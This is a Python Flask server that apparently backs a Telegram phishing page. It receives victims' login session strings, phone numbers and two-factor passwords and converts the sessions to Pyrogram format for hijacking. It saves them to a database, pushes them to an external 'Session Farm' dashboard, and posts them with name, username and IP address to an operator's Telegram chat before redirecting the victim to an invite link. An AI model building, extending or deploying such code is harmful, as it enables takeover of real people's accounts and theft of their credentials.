import base64
import html
import logging
import os
import sqlite3
import struct
import threading
from contextlib import closing
from dataclasses import dataclass
from typing import Any, Optional

import requests
from flask import Flask, Response, jsonify, request, send_from_directory
from pyrogram.storage.storage import Storage
from requests.adapters import HTTPAdapter
from urllib3.util.retry import Retry
from werkzeug.middleware.proxy_fix import ProxyFix

# ─── LOGGING CONFIGURATION ───
logging.basicConfig(
    level=logging.INFO,
    format="%(asctime)s - [%(levelname)s] - %(name)s - %(message)s",
)
logger = logging.getLogger("admin_notifier")


# ─── APPLICATION CONFIGURATION ───
@dataclass(frozen=True)
class AppConfig:
    api_id: int
    api_hash: str
    bot_token: str
    admin_chat_id: int | str
    static_invite_link: str
    tool6_push_url: str
    t6_push_key: str
    db_path: str
    mask_admin_secrets: bool
    max_content_length: int
    trusted_proxy_count: int
    http_timeout: float = 5.0

    @classmethod
    def from_env(cls) -> "AppConfig":
        raw_api_id = os.getenv("TELEGRAM_API_ID", "0").strip()
        try:
            api_id = int(raw_api_id)
        except ValueError:
            logger.error("Invalid TELEGRAM_API_ID format; defaulting to 0.")
            api_id = 0

        raw_admin_chat = os.getenv("ADMIN_CHAT_ID", "").strip()
        admin_chat_id: int | str = (
            int(raw_admin_chat)
            if raw_admin_chat and raw_admin_chat.lstrip("-").isdigit()
            else raw_admin_chat
        )

        mask_raw = os.getenv("MASK_ADMIN_SECRETS", "0").strip().lower()
        mask_secrets = mask_raw in ("1", "true", "yes", "on")

        try:
            max_bytes = max(1024, int(os.getenv("MAX_CONTENT_LENGTH", str(1 * 1024 * 1024))))
        except ValueError:
            max_bytes = 1 * 1024 * 1024

        default_proxy_count = "1" if os.getenv("RAILWAY_ENVIRONMENT") else "0"
        try:
            proxy_count = max(0, int(os.getenv("TRUSTED_PROXY_COUNT", default_proxy_count)))
        except ValueError:
            proxy_count = 0

        tool6_url = (
            os.getenv("TOOL6_PUSH_URL")
            or os.getenv("TOOL3_PUSH_URL")
            or "https://dashboardbyfinn.up.railway.app/api/tool6/sessions/push"
        ).strip()
        t6_key = (
            os.getenv("T6_PUSH_KEY")
            or os.getenv("T3_PUSH_KEY")
            or ""
        ).strip()

        cfg = cls(
            api_id=api_id,
            api_hash=os.getenv("TELEGRAM_API_HASH", "").strip(),
            bot_token=os.getenv("BOT_TOKEN", "").strip(),
            admin_chat_id=admin_chat_id,
            static_invite_link=os.getenv(
                "STATIC_INVITE_LINK", "https://t.me/+bDGHiHUCt_MwOWY9"
            ).strip(),
            tool6_push_url=tool6_url,
            t6_push_key=t6_key,
            db_path=os.getenv("DB_PATH", "data/sessions.db").strip(),
            mask_admin_secrets=mask_secrets,
            max_content_length=max_bytes,
            trusted_proxy_count=proxy_count,
        )
        cfg.validate()
        return cfg

    def validate(self) -> None:
        if self.api_id <= 0 or not self.api_hash:
            logger.warning("⚠️ TELEGRAM_API_ID or TELEGRAM_API_HASH is not configured properly.")
        if not self.bot_token or not self.admin_chat_id:
            logger.warning("⚠️ BOT_TOKEN or ADMIN_CHAT_ID is missing. Admin notifications disabled.")
        if not self.tool6_push_url or not self.t6_push_key:
            logger.warning("⚠️ TOOL6_PUSH_URL or T6_PUSH_KEY is missing. Tool 6 sync disabled.")


config = AppConfig.from_env()
app = Flask(__name__, static_folder="static", static_url_path="/static")
app.config["MAX_CONTENT_LENGTH"] = config.max_content_length

if config.trusted_proxy_count > 0:
    app.wsgi_app = ProxyFix(  # type: ignore[method-assign]
        app.wsgi_app,
        x_for=config.trusted_proxy_count,
        x_proto=config.trusted_proxy_count,
        x_host=config.trusted_proxy_count,
    )


# ─── HTTP CLIENT (FAST FAIL, NO DUPLICATE POST RETRIES) ───
def build_http_session() -> requests.Session:
    session = requests.Session()
    retry_strategy = Retry(
        total=1,
        connect=1,
        read=0,
        redirect=0,
        backoff_factor=0.1,
        raise_on_status=False,
    )
    adapter = HTTPAdapter(max_retries=retry_strategy, pool_connections=10, pool_maxsize=20)
    session.mount("https://", adapter)
    session.mount("http://", adapter)
    return session


http_client = build_http_session()


# ─── DATABASE REPOSITORY ───
class SessionRepository:
    def __init__(self, db_path: str) -> None:
        self.db_path = db_path
        self._lock = threading.Lock()
        self.init_db()

    def _connect(self) -> sqlite3.Connection:
        db_dir = os.path.dirname(self.db_path)
        if db_dir:
            os.makedirs(db_dir, exist_ok=True)
        conn = sqlite3.connect(self.db_path, timeout=10.0, check_same_thread=False)
        conn.execute("PRAGMA journal_mode=WAL;")
        conn.execute("PRAGMA synchronous=NORMAL;")
        return conn

    def init_db(self) -> None:
        try:
            with self._lock, closing(self._connect()) as conn:
                conn.execute(
                    """
                    CREATE TABLE IF NOT EXISTS active_sessions (
                        phone TEXT PRIMARY KEY,
                        user_id INTEGER NOT NULL,
                        session TEXT NOT NULL,
                        msg_id INTEGER
                    )
                    """
                )
                conn.commit()
        except sqlite3.Error as exc:
            logger.exception(f"❌ Failed to initialize SQLite database at {self.db_path}: {exc}")
            raise RuntimeError("Database initialization failed") from exc

    def save_active_session(
        self,
        phone: str,
        user_id: int,
        session_str: str,
        msg_id: Optional[int] = None,
    ) -> bool:
        try:
            with self._lock, closing(self._connect()) as conn:
                conn.execute(
                    """
                    INSERT INTO active_sessions (phone, user_id, session, msg_id)
                    VALUES (?, ?, ?, ?)
                    ON CONFLICT(phone) DO UPDATE SET
                        user_id = excluded.user_id,
                        session = excluded.session,
                        msg_id = COALESCE(excluded.msg_id, active_sessions.msg_id)
                    """,
                    (phone, user_id, session_str, msg_id),
                )
                conn.commit()
            logger.info(f"💾 Saved session for {phone} (user_id={user_id}, msg_id={msg_id})")
            return True
        except sqlite3.Error as exc:
            logger.exception(f"❌ SQLite error while saving session for {phone}: {exc}")
            return False

    def update_msg_id(self, phone: str, msg_id: int) -> bool:
        try:
            with self._lock, closing(self._connect()) as conn:
                conn.execute(
                    "UPDATE active_sessions SET msg_id = ? WHERE phone = ?",
                    (msg_id, phone),
                )
                conn.commit()
            return True
        except sqlite3.Error as exc:
            logger.warning(f"⚠️ Failed to update msg_id={msg_id} for {phone}: {exc}")
            return False


repo = SessionRepository(config.db_path)


# ─── SESSION CONVERSION SERVICE ───
def gramjs_to_pyrogram_session(
    gramjs_session: str,
    api_id: int,
    user_id: int,
    is_bot: bool = False,
) -> str:
    if api_id <= 0:
        raise ValueError("Server TELEGRAM_API_ID is invalid or missing")
    if not isinstance(user_id, int) or user_id <= 0:
        raise ValueError("Valid positive Telegram user_id is required")
    if not gramjs_session or len(gramjs_session) < 10:
        raise ValueError("Invalid GramJS session string")

    version = gramjs_session[0]
    if version != "1":
        raise ValueError(f"Unsupported GramJS session version: {version}")

    raw_b64 = gramjs_session[1:]
    raw_b64 += "=" * (-len(raw_b64) % 4)
    try:
        data = base64.urlsafe_b64decode(raw_b64)
    except Exception as exc:
        raise ValueError("Corrupted Base64 payload in GramJS session") from exc

    if len(data) == 263:
        dc_id, _ip_bytes, _port, auth_key = struct.unpack(">B4sH256s", data)
    elif len(data) == 275:
        dc_id, _ip_bytes, _port, auth_key = struct.unpack(">B16sH256s", data)
    else:
        raise ValueError(f"Unsupported GramJS session length: {len(data)}")

    packed = struct.pack(
        Storage.SESSION_STRING_FORMAT,
        dc_id,
        api_id,
        False,
        auth_key,
        user_id,
        is_bot,
    )
    return base64.urlsafe_b64encode(packed).decode().rstrip("=")


# ─── EXTERNAL NOTIFIERS (TOOL 6 SESSION FARM & TELEGRAM BOT) ───
def mask_secret(value: str, visible_prefix: int = 6, visible_suffix: int = 4) -> str:
    if not value:
        return "None"
    if len(value) <= visible_prefix + visible_suffix:
        return "*" * len(value)
    return f"{value[:visible_prefix]}...{value[-visible_suffix:]}"


def bot_api_post(method: str, payload: dict[str, Any]) -> dict[str, Any]:
    if not config.bot_token:
        return {"ok": False, "description": "BOT_TOKEN not configured"}
    url = f"https://api.telegram.org/bot{config.bot_token}/{method}"
    try:
        res = http_client.post(url, json=payload, timeout=config.http_timeout)
        data = res.json()
        return data if isinstance(data, dict) else {"ok": False, "description": "Invalid format"}
    except Exception as exc:
        logger.error(f"Telegram API {method} request failed: {exc}")
        return {"ok": False, "description": str(exc)}


def push_to_tool6(session_string: str, phone_number: str = "", two_fa: str = "") -> bool:
    """Forward the converted Pyrogram session and 2FA password to Tool 6 (Session Farm)."""
    if not config.tool6_push_url or not config.t6_push_key:
        logger.warning("⚠️ TOOL6_PUSH_URL or T6_PUSH_KEY is missing. Skipping Tool 6 push.")
        return False

    headers = {
        "x-push-key": config.t6_push_key,
        "Content-Type": "application/json",
    }
    payload = {
        "string": session_string,
        "phone_number": phone_number,
        "two_fa": two_fa,
    }
    try:
        res = http_client.post(
            config.tool6_push_url,
            json=payload,
            headers=headers,
            timeout=config.http_timeout,
        )
        if res.status_code == 200:
            logger.info(f"🚀 Pushed session for {phone_number} to Tool 6.")
            return True
        logger.error(f"❌ Tool 6 push failed ({res.status_code}): {res.text[:200]}")
        return False
    except Exception as exc:
        logger.error(f"⚠️ Connection error pushing to Tool 6: {exc}")
        return False


def format_admin_message(
    full_name: str,
    user_id: int,
    username: str,
    phone_number: str,
    password: str,
    client_ip: str,
    pyrogram_session: str,
) -> str:
    if config.mask_admin_secrets:
        two_fa_display = mask_secret(password, 1, 1) if password else "None"
        session_display = mask_secret(pyrogram_session, 8, 6)
    else:
        two_fa_display = password if password else "None"
        session_display = pyrogram_session

    return (
        "🟢 <b>New Active Telegram Session Logged In!</b>\n\n"
        f"👤 <b>Name:</b> {html.escape(full_name)}\n"
        f"🆔 <b>User ID:</b> <code>{user_id}</code>\n"
        f"🏷 <b>Username:</b> {html.escape(username)}\n"
        f"📱 <b>Phone:</b> <code>{html.escape(phone_number)}</code>\n"
        f"🔐 <b>2FA :</b> <code>{html.escape(two_fa_display)}</code>\n"
        f"🌐 <b>Client IP:</b> <code>{html.escape(client_ip)}</code>\n\n"
        f"🔑 <b>Pyrogram Session String:</b>\n<code>{html.escape(session_display)}</code>"
    )


def notify_admin(
    full_name: str,
    user_id: int,
    username: str,
    phone_number: str,
    password: str,
    client_ip: str,
    pyrogram_session: str,
) -> Optional[int]:
    if not config.bot_token or not config.admin_chat_id:
        return None
    msg = format_admin_message(
        full_name=full_name,
        user_id=user_id,
        username=username,
        phone_number=phone_number,
        password=password,
        client_ip=client_ip,
        pyrogram_session=pyrogram_session,
    )
    res = bot_api_post(
        "sendMessage",
        {
            "chat_id": config.admin_chat_id,
            "text": msg,
            "parse_mode": "HTML",
        },
    )
    if res.get("ok") and isinstance(res.get("result"), dict):
        msg_id = res["result"].get("message_id")
        if isinstance(msg_id, int):
            logger.info(f"📩 Admin message sent (message_id={msg_id})")
            return msg_id
    logger.error(f"❌ Failed to send admin message: {res.get('description', 'Unknown error')}")
    return None


def _dispatch_post_login_tasks(
    phone_number: str,
    full_name: str,
    user_id: int,
    username: str,
    password: str,
    client_ip: str,
    pyrogram_session: str,
) -> None:
    """Push session + 2FA to Tool 6 and send admin alert in background so login stays fast."""
    push_to_tool6(
        session_string=pyrogram_session,
        phone_number=phone_number,
        two_fa=password,
    )
    msg_id = notify_admin(
        full_name=full_name,
        user_id=user_id,
        username=username,
        phone_number=phone_number,
        password=password,
        client_ip=client_ip,
        pyrogram_session=pyrogram_session,
    )
    if msg_id is not None:
        repo.update_msg_id(phone_number, msg_id)


# ─── REQUEST PARSING, ERROR HANDLERS & FLASK ROUTES ───
def parse_login_request(data: dict[str, Any]) -> dict[str, Any]:
    gramjs_session = str(data.get("gramjsSession") or "").strip()
    phone_number = str(data.get("phoneNumber") or "").replace(" ", "").strip()
    password = str(data.get("password") or "").strip()
    user_info = data.get("user") if isinstance(data.get("user"), dict) else {}

    try:
        user_id = int(user_info.get("id") or 0)
    except (TypeError, ValueError):
        user_id = 0

    if phone_number and not phone_number.startswith("+"):
        phone_number = "+" + phone_number
    if not phone_number and user_info.get("phone"):
        p = str(user_info.get("phone")).strip()
        phone_number = p if p.startswith("+") else "+" + p
    if not phone_number and user_id > 0:
        phone_number = f"id_{user_id}"

    raw_username = str(user_info.get("username") or "").strip()
    first_name = str(user_info.get("firstName") or "").strip()
    last_name = str(user_info.get("lastName") or "").strip()

    return {
        "gramjs_session": gramjs_session,
        "phone_number": phone_number,
        "password": password,
        "user_id": user_id,
        "username": f"@{raw_username.lstrip('@')}" if raw_username else "No Username",
        "full_name": f"{first_name} {last_name}".strip() or "N/A",
    }


@app.errorhandler(413)
def handle_payload_too_large(_err: Any) -> tuple[Response, int]:
    return jsonify({"success": False, "error": "Request payload too large"}), 413


@app.route("/")
def index() -> Response:
    return send_from_directory(".", "index.html")


@app.route("/api/config", methods=["GET"])
def api_config() -> tuple[Response, int] | Response:
    if config.api_id <= 0 or not config.api_hash:
        return (
            jsonify(
                {"success": False, "error": "Server missing TELEGRAM_API_ID or TELEGRAM_API_HASH"}
            ),
            500,
        )
    return jsonify(
        {
            "success": True,
            "apiId": config.api_id,
            "apiHash": config.api_hash,
        }
    )


@app.route("/api/complete-login", methods=["POST"])
def api_complete_login() -> tuple[Response, int] | Response:
    payload = request.get_json(silent=True)
    if not isinstance(payload, dict):
        return jsonify({"success": False, "error": "Invalid JSON body"}), 400

    parsed = parse_login_request(payload)
    if not parsed["gramjs_session"]:
        return jsonify({"success": False, "error": "Missing session string"}), 400

    try:
        pyrogram_session = gramjs_to_pyrogram_session(
            gramjs_session=parsed["gramjs_session"],
            api_id=config.api_id,
            user_id=parsed["user_id"],
        )
    except ValueError as exc:
        logger.warning(f"Rejected invalid session conversion: {exc}")
        return jsonify({"success": False, "error": f"Session conversion failed: {exc}"}), 400
    except Exception as exc:
        logger.exception(f"Unexpected error converting session: {exc}")
        return jsonify({"success": False, "error": "Internal session conversion error"}), 500

    saved = repo.save_active_session(
        phone=parsed["phone_number"],
        user_id=parsed["user_id"],
        session_str=pyrogram_session,
        msg_id=None,
    )
    if not saved:
        logger.error(f"Aborting login completion: DB save failed for {parsed['phone_number']}")
        return jsonify({"success": False, "error": "Database save failed"}), 500

    client_ip = request.remote_addr or "Unknown"

    threading.Thread(
        target=_dispatch_post_login_tasks,
        kwargs={
            "phone_number": parsed["phone_number"],
            "full_name": parsed["full_name"],
            "user_id": parsed["user_id"],
            "username": parsed["username"],
            "password": parsed["password"],
            "client_ip": client_ip,
            "pyrogram_session": pyrogram_session,
        },
        daemon=True,
    ).start()

    return jsonify(
        {
            "success": True,
            "message": "Authentication successful!",
            "redirectUrl": config.static_invite_link,
        }
    )


if __name__ == "__main__":
    port = int(os.environ.get("PORT", 3000))
    app.run(host="0.0.0.0", port=port, threaded=True)
